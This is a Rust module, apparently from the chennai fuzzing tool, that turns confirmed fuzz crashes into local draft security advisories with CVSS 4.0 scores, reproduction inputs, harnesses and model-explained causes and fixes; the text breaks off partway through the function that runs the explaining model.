//! A write-up of a confirmed result for the maintainers of the code: what fails and why, who can do it, a
//! score, the input with the harness that shows it, a repair, and who found it.
//!
//! What was run and measured comes from the run. A model can add what it read in the code, and that is
//! marked. Everything stays in a folder on this computer: chennai sends nothing.

use super::store::{self, hex};
use super::refute::{Privileges, Review};
use super::{Found, Run, Verdict, finding, known, languages, spec, words};
use crate::agent::budget::Limits;
use crate::agent::markdown::{clip, code_span, fence, inline, prose, visible};
use crate::agent::orchestrator::{Isolated, run_subagent_with};
use crate::agent::provider::AgentEvent;
use crate::agent::review::dispatch_read_only;
use crate::agent::{AgentCtx, ToolExecResult, parse_frontmatter, tools};
use crate::shared::places;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};
use std::sync::LazyLock;

pub const FOLDER: &str = "advisories";
pub const TOOL: &str = "fuzz_advisory";
const ROLE: &str = include_str!("../../agents/roles/advisory-writer.md");
const TEXT: &str = "advisory.md";
const FACTS: &str = "advisory.json";
const HOME: &str = "https://github.com/AppThreat/chennai";
/// Above this an input is only in its file.
const MOST_SHOWN: usize = 2048;
const MOST_HARNESS: usize = 12_000;
/// What a model can say in one field.
const MOST_SAID: usize = 6000;

/// Who can hand in the input, which decides the score more than the defect does.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize, clap::ValueEnum)]
#[serde(rename_all = "snake_case")]
pub enum Exposure {
    /// The code takes it from the network, with no one in between.
    Network,
    /// Someone has to give a file to the program.
    Local,
    #[default]
    Unknown,
}

/// The effects of a defect as CVSS 4.0 names them, and the scores for input from the network and from a file.
/// The scores are those of the calculator of FIRST for these vectors.
struct Effect {
    confidentiality: char,
    integrity: char,
    availability: char,
    /// Without an account, with one, and with the rights of an administrator.
    network: [f32; 3],
    local: f32,
}

const fn effect(confidentiality: char, integrity: char, availability: char, network: [f32; 3], local: f32) -> Effect {
    Effect { confidentiality, integrity, availability, network, local }
}

const ENDS: Effect = effect('N', 'N', 'H', [8.7, 7.1, 6.9], 6.8);
const DISTURBS: Effect = effect('N', 'N', 'L', [6.9, 5.3, 5.1], 4.8);
const RUNS_CODE: Effect = effect('H', 'H', 'H', [9.3, 8.7, 8.6], 8.5);
const TOUCHES: Effect = effect('L', 'L', 'N', [6.9, 5.3, 5.1], 4.8);
const ASKS: Effect = effect('L', 'N', 'N', [6.9, 5.3, 5.1], 4.8);
const READS_MEMORY: Effect = effect('L', 'N', 'H', [8.8, 7.1, 7.0], 6.9);
const WRITES_MEMORY: Effect = effect('L', 'L', 'H', [8.8, 7.2, 7.0], 6.9);
const MISLEADS: Effect = effect('N', 'L', 'N', [6.9, 5.3, 5.1], 4.8);

/// The effect that was shown, and why it is rated so. Never more than the run is a proof of.
fn shown(run: &Run, found: &Found) -> (&'static Effect, &'static str) {
    let managed = !matches!(spec::Language::parse(&run.language), Some(spec::Language::Go | spec::Language::Rust | spec::Language::C | spec::Language::Program));
    match (found.kind.as_str(), found.cwe.as_str()) {
        _ if found.corrupts_memory() => (&WRITES_MEMORY, "Memory was used where it must not be. Whether that can be made to run code was not tested, and if it can, the score is higher."),
        ("sanitizer", "CWE-125") => (&READS_MEMORY, "Memory outside of its bounds was read, which ends the program or can show what is there."),
        ("check", "CWE-78") => (&RUNS_CODE, "The input ran a program in the container, so whoever writes it can run commands."),
        ("check", "CWE-1321") => (&TOUCHES, "The input changed what every object of the program has. What that leads to depends on the code around it."),
        ("check", "CWE-88" | "CWE-22") => (&TOUCHES, "The input got at an argument or a file that is not meant for it. What that leads to depends on the program or the file, and it can be more."),
        ("check", "CWE-918") => (&ASKS, "The input chose the host that is asked."),
        ("check" | "lost_result" | "difference", _) => (&MISLEADS, "The result is wrong or incomplete, and no error says so."),
        ("hang", _) => (&ENDS, "The program was still busy after ten seconds and had to be ended."),
        ("writes", _) => (&ENDS, "The program wrote, or reserved on the disk, far more than the input holds, until a limit of the container stopped it. Where there is no such limit, the disk fills up."),
        ("memory", _) => (&ENDS, "The program took memory out of all proportion to the input, until it or others beside it are ended."),
        ("panic" | "crash", cwe) if managed && cwe != "CWE-674" => {
            (&DISTURBS, "The code raised an error that no one meant. A caller that catches every error loses this input only. Where it ends the whole service, the effect on availability is high and not low.")
        }
        _ => (&ENDS, "The program ended."),
    }
}

/// A CVSS 4.0 score with its vector.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Score {
    pub score: f32,
    pub vector: String,
}

impl Score {
    /// `network` is what the attacker needs there, for input that comes from it.
    fn of(effect: &Effect, network: Option<Privileges>) -> Score {
        let (way, score) = match network {
            Some(Privileges::None) => ("AV:N/AC:L/AT:N/PR:N/UI:N", effect.network[0]),
            Some(Privileges::Low) => ("AV:N/AC:L/AT:N/PR:L/UI:N", effect.network[1]),
            Some(Privileges::High) => ("AV:N/AC:L/AT:N/PR:H/UI:N", effect.network[2]),
            None => ("AV:L/AC:L/AT:N/PR:N/UI:P", effect.local),
        };
        let Effect { confidentiality, integrity, availability, .. } = effect;
        Score { score, vector: format!("CVSS:4.0/{way}/VC:{confidentiality}/VI:{integrity}/VA:{availability}/SC:N/SI:N/SA:N") }
    }

    pub fn severity(&self) -> &'static str {
        match self.score {
            9.0.. => "critical",
            7.0.. => "high",
            4.0.. => "medium",
            _ => "low",
        }
    }
}

/// What a model read in the code. Every field is text of the model, which was not checked.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Told {
    pub cause: String,
    pub who: String,
    pub exposure: Exposure,
    pub entry: String,
    pub effect: String,
    pub not_security: bool,
    pub fix: String,
    pub patch: String,
    pub test: String,
    pub others: String,
}

impl Told {
    /// From a call of [`tool`]. `network` counts only with a place of the project.
    pub fn of(project: &Path, input: &Value) -> Result<Told, String> {
        if let Some(why) = crate::agent::invalid_arguments(input) {
            return Err(why);
        }
        let text = |key: &str| clip(input[key].as_str().unwrap_or_default().trim(), MOST_SAID);
        let exposure = match input["exposure"].as_str().unwrap_or_default() {
            "network" => Exposure::Network,
            "local" => Exposure::Local,
            "unknown" | "" => Exposure::Unknown,
            _ => return Err("'exposure' is network, local or unknown".into()),
        };
        let entry = text("entry");
        if exposure == Exposure::Network && !is_place(project, &entry) {
            return Err("for 'network', 'entry' has to be the file and line of this project where the input comes from the network, such as src/server.py:40. Without one, say local or unknown".into());
        }
        let told = Told {
            cause: text("cause"),
            who: text("who"),
            exposure,
            entry,
            effect: text("effect"),
            not_security: input["security"] == false,
            fix: text("fix"),
            patch: text("patch"),
            test: text("test"),
            others: text("others"),
        };
        let needed = [("cause", &told.cause), ("who", &told.who), ("fix", &told.fix)];
        let missing = needed.into_iter().find(|(_, text)| text.is_empty()).map(|(name, _)| name);
        missing.map_or(Ok(told), |name| Err(format!("'{name}' is missing")))
    }
}

/// Whether `text` is `file:line` of the project, with a line that the file has.
pub(super) fn is_place(project: &Path, text: &str) -> bool {
    let Some((file, line)) = text.rsplit_once(':') else { return false };
    let Ok(line) = line.parse::<usize>() else { return false };
    spec::is_inside(file) && store::read_back(&project.join(file), 8 << 20).is_ok_and(|t| line > 0 && String::from_utf8_lossy(&t).lines().count() >= line)
}

/// How write-ups are made.
#[derive(Debug, Clone, Default)]
pub struct Options {
    /// What a person says, which counts more than what a model does.
    pub exposure: Option<Exposure>,
    /// Who else is to be named.
    pub credit: Option<String>,
    /// Where they go, instead of the state of the project.
    pub folder: Option<PathBuf>,
}

/// A write-up that was made, also as `advisory.json` beside it.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Written {
    pub id: String,
    pub title: String,
    pub product: String,
    pub version: Option<String>,
    pub cwe: String,
    pub severity: String,
    pub cvss: Score,
    pub exposure: Exposure,
    /// Whether the text has a part that a model wrote.
    pub model: bool,
    #[serde(skip)]
    pub file: PathBuf,
}

static XML_PARENT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?s)<!--.*?-->|<parent>.*?</parent>|<dependencies>.*?</dependencies>|<build>.*?</build>").expect("the pattern is valid"));

/// The name and version that a manifest gives.
fn in_manifest(name: &str, text: &str) -> Option<(String, Option<String>)> {
    let some = |value: Option<&str>| value.map(str::trim).filter(|v| !v.is_empty() && !v.contains("${") && !v.contains("$(")).map(String::from);
    let tag = |tag: &str| {
        let bare = XML_PARENT.replace_all(text, "");
        let (_, after) = bare.split_once(&format!("<{tag}>"))?;
        some(after.split_once("</").map(|(value, _)| value))
    };
    match name {
        "package.json" | "composer.json" => {
            let all: Value = serde_json::from_str(text).ok()?;
            Some((some(all["name"].as_str())?, some(all["version"].as_str())))
        }
        "Cargo.toml" | "pyproject.toml" => {
            let all: toml::Value = toml::from_str(text).ok()?;
            let part = all.get("package").or_else(|| all.get("project")).or_else(|| all.get("tool")?.get("poetry"))?;
            Some((some(part.get("name")?.as_str())?, some(part.get("version").and_then(|v| v.as_str()))))
        }
        "go.mod" => Some((some(text.lines().find_map(|l| l.strip_prefix("module ")))?, None)),
        "pom.xml" => Some((tag("artifactId")?, tag("version"))),
        _ if name.ends_with("proj") => {
            let named = tag("PackageId").or_else(|| tag("AssemblyName")).or_else(|| some(name.rsplit_once('.').map(|n| n.0)))?;
            Some((named, tag("Version").or_else(|| tag("VersionPrefix"))))
        }
        _ => None,
    }
}

/// What the code is part of: the nearest manifest above the file that names itself, or else the folder.
fn product(project: &Path, file: &str) -> (String, Option<String>) {
    let mut at = if spec::is_inside(file) { project.join(file) } else { project.join("x") };
    while at.pop() && at.starts_with(project) {
        let mut names: Vec<String> = ["package.json", "Cargo.toml", "pyproject.toml", "composer.json", "pom.xml", "go.mod"].map(String::from).into();
        let here = std::fs::read_dir(&at).into_iter().flatten().flatten().filter_map(|e| e.file_name().into_string().ok());
        let mut own: Vec<String> = here.filter(|n| [".csproj", ".fsproj", ".vbproj"].iter().any(|e| n.ends_with(e))).collect();
        own.sort();
        names.extend(own);
        for name in names {
            let Ok(bytes) = store::read_back(&at.join(&name), 4 << 20) else { continue };
            if let Some(found) = in_manifest(&name, &String::from_utf8_lossy(&bytes)) {
                return found;
            }
        }
    }
    (project.file_name().map_or_else(|| places::name_of(project), |n| n.to_string_lossy().into_owned()), None)
}

/// The name of chennai with its version, as a credit gives it.
pub fn credit() -> String {
    format!("AppThreat/chennai {} (`chennai fuzz`), {HOME}", env!("CARGO_PKG_VERSION"))
}

fn base64(bytes: &[u8]) -> String {
    const LETTERS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for (at, part) in bytes.chunks(3).enumerate() {
        if at > 0 && at % 19 == 0 {
            out.push('\n');
        }
        let all = part.iter().fold(0u32, |n, b| n << 8 | u32::from(*b)) << (8 * (3 - part.len()));
        for n in 0..4 {
            out.push(if n <= part.len() { LETTERS[(all >> (18 - 6 * n) & 63) as usize] as char } else { '=' });
        }
    }
    out
}

/// Whether text shows an input as it is.
fn is_plain(bytes: &[u8]) -> bool {
    let plain = |c: char| c == '\n' || c == '\t' || (!c.is_control() && !c.is_whitespace()) || c == ' ';
    std::str::from_utf8(bytes).is_ok_and(|t| t.chars().all(plain) && visible(t) == t && !t.lines().any(|l| l.ends_with([' ', '\t'])) && !t.trim_end_matches('\n').is_empty() && !t.ends_with("\n\n"))
}

/// The line that failed, with a few around it.
fn code_at(project: &Path, found: &Found) -> Option<(String, String)> {
    let place = found.own_place()?;
    let line = place.line? as usize;
    let bytes = store::read_back(&project.join(&place.file), 8 << 20).ok()?;
    let text = String::from_utf8_lossy(&bytes).into_owned();
    let first = line.saturating_sub(5);
    let lines: Vec<String> = text
        .lines()
        .enumerate()
        .skip(first)
        .take(9)
        .map(|(n, l)| format!("{} {:>5} {}", if n + 1 == line { ">" } else { " " }, n + 1, clip(l, 200)))
        .collect();
    (!lines.is_empty()).then(|| (format!("{}:{line}", place.file), crate::agent::redact::redact_secrets(&lines.join("\n"))))
}

/// A patch of an earlier `chennai agent --patches` for this finding, that this user's chennai wrote and did not
/// reject.
fn kept_patch(project: &Path, run: &Run, found: &Found) -> Option<(String, String)> {
    let id = finding::finding(project, run, found).id;
    let all = crate::fix::load(&places::reports(project), Some(project), &id);
    let usable = |v| matches!(v, Some(crate::fix::Verdict::Verified | crate::fix::Verdict::Reviewed));
    let patch = all.proposals.into_iter().find(|p| p.trusted && usable(p.verdict))?;
    let text = String::from_utf8(store::read_back(&patch.path, 256 * 1024).ok()?).ok()?;
    Some((format!("{} {}", patch.title, patch.verdict.map_or("", crate::fix::Verdict::means)), text))
}

/// Paragraphs of a model, in which no markup of its own counts.
fn said(text: &str) -> String {
    text.split("\n\n").map(|p| prose(p.trim())).filter(|p| !p.is_empty()).collect::<Vec<_>>().join("\n\n")
}

fn exposed(exposure: Exposure, needs: Privileges) -> &'static str {
    match exposure {
        Exposure::Network if needs == Privileges::Low => "that the input comes from the network, from someone with an ordinary account",
        Exposure::Network if needs == Privileges::High => "that the input comes from the network, from someone with the rights of an administrator",
        Exposure::Network => "that the input comes from the network, without an account and without anyone's help",
        Exposure::Local => "that someone hands the program a file",
        Exposure::Unknown => "that someone hands the program a file, which is the lower one, because it is not known how the input gets there",
    }
}

/// What came of trying to disprove the result.
fn about_review(review: &Review) -> String {
    let came = match review.verdict {
        crate::agent::record::Verdict::Upheld => "found no reason against it",
        crate::agent::record::Verdict::Refuted => "speaks against it",
        crate::agent::record::Verdict::NotAssessed => "came to no answer",
    };
    let mut out = format!("A review by a model tried to disprove the result, and {came}. The attacker in question was {}.\n\n{}\n\n", inline(review.attacker.trim_end_matches('.')), said(&review.reason));
    if !review.entry.is_empty() {
        out.push_str(&format!("The input of this attacker comes in at {}.\n\n", code_span(&review.entry)));
    }
    if !review.handled.is_empty() {
        out.push_str(&format!("The error gets to {}.\n\n", code_span(&review.handled)));
    }
    if !review.citations.is_empty() {
        let places: Vec<String> = review.citations.iter().map(|c| code_span(&format!("{}:{}", c.file, c.line.unwrap_or(1)))).collect();
        out.push_str(&format!("It rests on {}.\n\n", places.join(", ")));
    }
    if !review.against.is_empty() {
        out.push_str(&format!("Against the refutation: {}.\n\n", inline(review.against.trim_end_matches('.'))));
    }
    if !review.elsewhere.is_empty() {
        let places: Vec<String> = review.elsewhere.iter().map(|p| code_span(p)).collect();
        out.push_str(&format!("By that review the same mistake may take such input at {} as well. Nothing was run there.\n\n", places.join(", ")));
    }
    out
}

/// What the files of a target are called in the folder of a write-up.
const TARGET: &str = "target";

fn text(project: &Path, run: &Run, found: &Found, told: Option<&Told>, options: &Options, written: &Written, input: (&str, &[u8])) -> String {
    let (effect, why) = shown(run, found);
    let (file, bytes) = input;
    let mut out = format!("# {}: {}\n\n", inline(&written.product), inline(&written.title));
    out.push_str("> Draft. chennai wrote it from a fuzz run");
    out.push_str(if told.is_some() { ", and a model wrote the parts that say so" } else { "" });
    out.push_str(". Nothing was sent. Read it, check what it says, and tell the maintainers in private.\n\n");

    let version = written.version.as_deref().map_or("not named by its manifest".into(), code_span);
    let commit = crate::memory::repo::Repo::open(project).ok().map(|r| r.checked_out().as_str().to_string()).filter(|c| !c.is_empty() && found.package().is_none());
    out.push_str(&format!("- **Product:** {}, version {version}", code_span(&written.product)));
    out.push_str(&commit.map_or(String::new(), |c| format!(", commit `{c}`")));
    out.push_str(". Other versions were not tested.\n");
    out.push_str(&format!("- **Severity:** {}, {:.1}, `{}`\n", written.severity, written.cvss.score, written.cvss.vector));
    out.push_str(&format!("- **Weakness:** {}\n- **Result:** `{}` of the fuzz target {}\n", inline(&found.cwe), found.id, code_span(&run.target)));
    let also = options.credit.as_deref().map(str::trim).filter(|c| !c.is_empty()).map_or(String::new(), |c| format!("{}, with ", inline(c)));
    out.push_str(&format!("- **Credit:** found by {also}{}\n\n", credit()));

    let place = words::where_is(found);
    let at = if place.is_empty() { String::new() } else { format!(" at {}", code_span(&place)) };
    out.push_str(&format!("## Summary\n\n{}{at}: {}. {}\n\n", words::capital(words::kind(&found.kind)), inline(found.summary.trim_end_matches('.')), words::effect(found)));
    if let Some(told) = told.filter(|t| !t.effect.is_empty()) {
        out.push_str(&format!("{}\n\n", said(&told.effect)));
    }

    out.push_str("## Who can do it\n\n");
    if let Some(review) = &found.review {
        out.push_str(&about_review(review));
    }
    if let Some(told) = told {
        out.push_str(&format!("{} (written by a model from the code)\n\n", said(&told.who)));
        if told.not_security {
            out.push_str("The model takes this for a plain defect and not for a vulnerability.\n\n");
        }
        // The review said so already.
        if !told.entry.is_empty() && found.review.as_ref().is_none_or(|r| r.entry != told.entry) {
            out.push_str(&format!("The input enters at {}.\n\n", code_span(&told.entry)));
        }
    }
    match known::of(&known::known_reach(project), &run.file, &run.function).filter(|_| !run.function.is_empty()) {
        Some(known) => out.push_str(&format!("The analysis of the code says of {}: {}. Whether this input gets there unchanged was not shown.\n\n", code_span(&run.function), inline(&known.how))),
        None if found.review.as_ref().is_some_and(Review::upheld) => {}
        None => out.push_str("The run gave the input to the code with a harness. That others can send it was not shown by it.\n\n"),
    }

    let needs = found.review.as_ref().map_or(Privileges::None, |r| r.privileges);
    let other = Score::of(effect, (written.exposure != Exposure::Network).then_some(needs));
    out.push_str(&format!("## Severity\n\n{why} The score of {:.1} is for the case {}.", written.cvss.score, exposed(written.exposure, needs)));
    out.push_str(&match written.exposure {
        Exposure::Network => format!(" Where someone has to hand over a file, it is {:.1}, {} (`{}`).\n\n", other.score, other.severity(), other.vector),
        _ => format!(" Where a service takes such input from the network, it is {:.1}, {} (`{}`).\n\n", other.score, other.severity(), other.vector),
    });
    if found.kind == "lost_result" && found.accepted == Some(false) {
        out.push_str("The tool that owns the format does not accept this file either, by the word of the case, so it may be no vulnerability at all.\n\n");
    }

    out.push_str("## Cause\n\n");
    if let Some(told) = told {
        out.push_str(&format!("{} (written by a model from the code)\n\n", said(&told.cause)));
    }
    if let Some((place, code)) = code_at(project, found) {
        out.push_str(&format!("{}:\n\n{}", code_span(&place), fence(&code)));
    }
    if !found.stack.is_empty() {
        let line = |p: &super::Place| {
            let line = p.line.map_or(String::new(), |l| format!(":{l}"));
            format!("{} {}{line}{}", p.function, p.file, p.package.as_ref().map_or(String::new(), |p| format!(" of {p}")))
        };
        let stack: Vec<String> = found.stack.iter().take(12).map(line).collect();
        out.push_str(&format!("The stack, the innermost first:\n\n{}", fence(&stack.join("\n"))));
    }

    if told.is_none() && found.stack.is_empty() {
        out.push_str("The run shows that it happens, and not at which line. Read the code that the harness calls.\n\n");
    }

    let (again, times) = found.repeated;
    out.push_str(&format!(
        "## Reproduce\n\nThe input is `{file}` beside this text, with {} and the SHA-256 `{}`. It failed in {again} of {times} new processes, after {} ms and with {} MB of memory, in the container image {}, without a network.\n\n",
        words::many(bytes.len() as u64, "byte"),
        hex(&Sha256::digest(bytes)),
        words::count(found.milliseconds),
        words::count(found.memory_kb / 1024),
        code_span(&run.image),
    ));
    if bytes.len() <= MOST_SHOWN && is_plain(bytes) {
        out.push_str(&fence(&String::from_utf8_lossy(bytes)));
    } else if bytes.len() <= MOST_SHOWN {
        out.push_str(&format!("In base64:\n\n{}", fence(&base64(bytes))));
    }
    if !found.lost.is_empty() {
        out.push_str(&format!("These records are in the file and were left out without an error:\n\n{}", fence(&found.lost.join("\n"))));
    }
    out.push_str(&format!(
        "With chennai, put the folder `{TARGET}` at `.chen/fuzz/{target}` of the project, read its harness, and run this in the project:\n\n```bash\nchennai fuzz repeat path/to/{file} --target {target} --allow-fuzz\n```\n\n",
        target = run.target
    ));
    if let Some((name, harness)) = harness(project, run) {
        out.push_str(&format!("Without chennai, give the bytes of the input to the code as this harness does, `{TARGET}/{name}`:\n\n{}", fence(&harness)));
    }
    out.push_str(&format!("The program said:\n\n{}", fence(&clip(&found.output, 3000))));

    out.push_str("## Suggested fix\n\n");
    if let Some((title, patch)) = kept_patch(project, run, found) {
        out.push_str(&format!("{}\n\n{}", inline(&title), fence(&clip(&patch, 20_000))));
    }
    if let Some(told) = told {
        out.push_str(&format!("{} (written by a model)\n\n", said(&told.fix)));
        if !told.patch.is_empty() {
            out.push_str(&format!("As a change, which was not applied or tested:\n\n{}", fence(&told.patch)));
        }
    } else {
        out.push_str(&format!("{}\n\n", inline(&finding::remediation(found))));
    }
    if let Some(package) = found.package() {
        out.push_str(&format!("The defect is in {}. {}\n\n", inline(package), words::dependency(&inline(package))));
    }
    if let Some(told) = told {
        if !told.test.is_empty() {
            out.push_str(&format!("A regression test, which was not run:\n\n{}", fence(&told.test)));
        }
        if !told.others.is_empty() {
            out.push_str(&format!("## Places with the same mistake\n\n{} (written by a model, and not run)\n\n", said(&told.others)));
        }
    }

    out.push_str("## What was not shown\n\n");
    if found.cwe != "CWE-78" {
        out.push_str("The run does not show that the input can run code. ");
    }
    out.push_str(&format!("It tried {} inputs in {}. {}\n", words::count(run.executions), words::time(run.seconds), words::NOT_SAFE));
    out
}

/// The harness of a target, for a person who does not use chennai.
fn harness(project: &Path, run: &Run) -> Option<(String, String)> {
    let target = store::load(project, &run.target).ok()?;
    let (folder, name) = if target.spec.existing.is_empty() {
        let name = languages::harness_files().into_iter().find(|f| target.folder.join(f).is_file())?;
        (target.folder, name)
    } else {
        (project.to_path_buf(), target.spec.file)
    };
    let text = String::from_utf8(store::read_back(&folder.join(&name), 1 << 20).ok()?).ok()?;
    Some((name, clip(&text, MOST_HARNESS)))
}

/// Write the advisory of `found` into a folder of its own, in the one for its severity.
pub fn write(project: &Path, run: &Run, found: &Found, told: Option<&Told>, options: &Options) -> Result<Written, String> {
    if found.verdict != Verdict::Confirmed {
        return Err(format!("{} is {}. A write-up is made only of what failed each time", found.id, words::verdict(found.verdict)));
    }
    let Some(review) = &found.review else {
        return Err(format!("{} was not reviewed. Nothing is written up before someone tried to disprove it: chennai fuzz review {0}, or the tool {1}", found.id, super::refute::TOOL));
    };
    let folder = store::run_folder(project, &run.target, &run.id);
    let bytes = store::read_back(&folder.join(found.best()), 64 << 20)?;
    // Where the two models differ, the lower score counts. One that was refuted never counts as open to all.
    let exposure = options.exposure.unwrap_or_else(|| match (told.map(|t| t.exposure).unwrap_or_default(), review.exposure) {
        (Exposure::Local, _) | (_, Exposure::Local) => Exposure::Local,
        (Exposure::Network, _) | (_, Exposure::Network) if !review.refuted() => Exposure::Network,
        _ => Exposure::Unknown,
    });
    let cvss = Score::of(shown(run, found).0, (exposure == Exposure::Network).then_some(review.privileges));
    let (product, version) = match found.package() {
        // A package is named with its version, as in `name@1.2.3`.
        Some(package) => match package.rsplit_once(['@', ' ']).filter(|(name, _)| !name.is_empty()) {
            Some((name, version)) => (name.to_string(), Some(version.to_string())),
            None => (package.to_string(), None),
        },
        None => product(project, found.own_place().map_or(run.file.as_str(), |p| p.file.as_str())),
    };
    let base = match &options.folder {
        Some(folder) => folder.clone(),
        None => {
            places::open(project)?;
            crate::session::layout::ignore(&places::project(project));
            store::folder(project).join(FOLDER)
        }
    };
    let mut written = Written {
        id: found.id.clone(),
        title: words::title(run, found),
        product,
        version,
        cwe: found.cwe.clone(),
        severity: cvss.severity().into(),
        cvss,
        exposure,
        model: told.is_some(),
        file: PathBuf::new(),
    };
    let band = band(&written.severity);
    // With another exposure it can have been in the other one.
    for (name, ..) in BANDS {
        let old = base.join(name).join(&found.id);
        crate::agent::seal::refuse_links(&old)?;
        if old.join(FACTS).is_file() {
            std::fs::remove_dir_all(&old).map_err(|e| format!("{}: {e}", old.display()))?;
        }
    }
    let to = base.join(band).join(&found.id);
    store::make(&to)?;
    let put = |name: &str, bytes: &[u8]| {
        let path = to.join(name);
        store::make(path.parent().unwrap_or(&to))?;
        std::fs::write(&path, bytes).map_err(|e| format!("{}: {e}", path.display()))
    };
    let ending = Path::new(&found.name).extension().and_then(|e| e.to_str()).filter(|e| e.len() <= 10 && e.bytes().all(|b| b.is_ascii_alphanumeric()));
    let input = ending.map_or("input.bin".to_string(), |e| format!("input.{e}"));
    put(&input, &bytes)?;
    if let Ok(target) = store::load(project, &run.target) {
        for name in store::own_files(&target.folder)? {
            put(&format!("{TARGET}/{name}"), &store::read_back(&target.folder.join(&name), 64 << 20)?)?;
        }
    }
    put(TEXT, text(project, run, found, told, options, &written, (&input, &bytes)).as_bytes())?;
    put(FACTS, serde_json::to_string_pretty(&written).unwrap_or_default().as_bytes())?;
    written.file = to.join(TEXT);
    index(&base)?;
    Ok(written)
}

/// The folders of the write-ups, each with the name of its list and what it holds.
const BANDS: [(&str, &str, &str); 2] = [
    ("critical-high", "CRITICAL-HIGH.md", "Critical and high"),
    ("medium-low", "MEDIUM-LOW.md", "Medium and low"),
];

fn band(severity: &str) -> &'static str {
    if matches!(severity, "critical" | "high") { BANDS[0].0 } else { BANDS[1].0 }
}

/// The write-ups below `base`, those with the highest score first.
pub fn all(base: &Path) -> Vec<Written> {
    let mut out: Vec<Written> = Vec::new();
    for (band, ..) in BANDS {
        for entry in std::fs::read_dir(base.join(band)).into_iter().flatten().flatten() {
            let read = store::read_back(&entry.path().join(FACTS), 1 << 20).ok();
            if let Some(mut one) = read.and_then(|b| serde_json::from_slice::<Written>(&b).ok()) {
                one.file = entry.path().join(TEXT);
                out.push(one);
            }
        }
    }
    out.sort_by(|a, b| b.cvss.score.total_cmp(&a.cvss.score).then_with(|| a.id.cmp(&b.id)));
    out
}

/// The two lists beside the folders.
fn index(base: &Path) -> Result<(), String> {
    let all = all(base);
    for (folder, name, title) in BANDS {
        let mut out = format!("# {title} results of fuzzing\n\nFound with {}. These are drafts, and nothing was sent.\n\n", credit());
        let own: Vec<&Written> = all.iter().filter(|w| band(&w.severity) == folder).collect();
        if own.is_empty() {
            out.push_str("There is none.\n");
        }
        for one in own {
            let version = one.version.as_deref().map_or(String::new(), |v| format!(" {}", inline(v)));
            let id = one.file.parent().and_then(Path::file_name).unwrap_or_default().to_string_lossy();
            out.push_str(&format!("- {} {:.1}, {}{version}: [{}]({folder}/{}/{TEXT})\n", inline(&one.severity), one.cvss.score, inline(&one.product), inline(&one.title), inline(&id)));
        }
        let path = base.join(name);
        crate::agent::seal::refuse_links(&path)?;
        std::fs::write(&path, out).map_err(|e| format!("{}: {e}", path.display()))?;
    }
    Ok(())
}

/// The tool with which a model explains a result, in chennai and over MCP.
pub fn tool() -> Value {
    let text = |about: &str| json!({ "type": "string", "description": about });
    json!({
        "name": TOOL,
        "description": "Write the advisory of a confirmed fuzz result, for the maintainers of the code. chennai adds the input, the harness, \
the measurements, the CVSS 4.0 score and the credit. You explain the cause, who can send the input and the repair, from the code that you \
read. It is written to a folder on this computer and sent nowhere.",
        "input_schema": {
            "type": "object",
            "properties": {
                "result": text("The id of the result, such as fuzz-1a2b3c4d"),
                "cause": text("Which line goes wrong with which value, and which check is missing, with files and lines"),
                "who": text("Who can hand in such an input, and its way through the code. Say so when you found none"),
                "exposure": { "type": "string", "enum": ["network", "local", "unknown"], "description": "network only when the code itself takes this input from the network" },
                "entry": text("The place where the input comes in, as file:line of the project. Needed for network"),
                "effect": text("What happens to a user of the project, whether a caller catches it, and what was not shown"),
                "security": { "type": "boolean", "description": "false when it is a plain defect and no vulnerability" },
                "fix": text("How to repair the cause for every input of this kind"),
                "patch": text("The smallest change that does it, as a unified diff, or nothing when you are not sure"),
                "test": text("A regression test in the style of the project"),
                "others": text("Other places with the same mistake, with file and line"),
            },
            "required": ["result", "cause", "who", "exposure", "fix"]
        }
    })
}

/// What a model is given about a result: what the run showed, the input, the harness and the analysis.
pub(super) fn shown_to_model(project: &Path, run: &Run, found: &Found, reach: &known::Reach) -> String {
    let tag = crate::agent::fence::PROJECT_TEXT;
    let quoted = |text: &str| format!("<{tag}>\n{}\n</{tag}>", crate::agent::fence::inside(tag, &crate::agent::redact::redact_secrets(text)));
    let input = store::read_back(&store::run_folder(project, &run.target, &run.id).join(found.best()), 64 << 20).unwrap_or_default();
    let input = if is_plain(&input) { clip(&String::from_utf8_lossy(&input), MOST_SHOWN) } else { format!("in base64, its first bytes: {}", base64(&input[..input.len().min(MOST_SHOWN)])) };
    let reach = known::said(reach, &run.file, &run.function);
    // An earlier review would only be repeated.
    let bare = Found { review: None, ..found.clone() };
    let ran = words::whole(project, run, &bare, 4000);
    let ran: Vec<&str> = ran.lines().filter(|l| !l.starts_with("  Not reviewed:")).collect();
    format!(
        "\nThe target is `{}` in {}.\n\nWhat the run showed:\n{}\n\nThe input:\n{}\n\nThe harness:\n{}\n\nWhat the analysis says of the function:\n{}\n",
        visible(&run.function),
        visible(&run.file),
        quoted(&ran.join("\n")),
        quoted(&input),
        quoted(&harness(project, run).map(|h| h.1).unwrap_or_default()),
        quoted(if reach.is_empty() { "nothing, which is not a no" } else { &reach }),
    )
}

/// Have the model of `ctx` read the code of `found` and explain it.
pub fn by_model(ctx: &AgentCtx, project: &Path, run: &Run, found: &Found, tell: &mut dyn FnMut(&str)) -> Result<Told, String> {
    let role = parse_frontmatter(ROLE);
    let mut definitions = tools::read_only_tool_definitions(ctx);
    definitions.push(tool());
    let reach = known::known_reach(project);
    let mut objective = format!("## Explain the result {}\n{}", found.id, shown_to_model(project, run, found, &reach));
    if let Some(review) = &found.review {
        objective.push_str(&format!("\nA review that tried to disprove it says, for the attacker \"{}\": {}. {}\n", review.attacker, words::reviewed(review), review.reason));
    }
    let mut outcome = None;
    let mut dispatch = |call: &str, name: &str, input: &Value| -> (ToolExecResult, bool) {
        if name != TOOL {
            tell(&format!("the model uses {}", visible(name)));
            return (dispatch_read_only(ctx, &definitions, call, name, input), false);
        }
        let answer = Told::of(project, input);
        let (content, is_error) = match answer {
            Ok(told) => {
                outcome = Some(told);
                ("written".to_string(), false)
            }
            Err(why) => (format!("not written: {why}"), true),
        };
        (ToolExecResult { call_id: call.into(), content, is_error }, !is_error)
    };
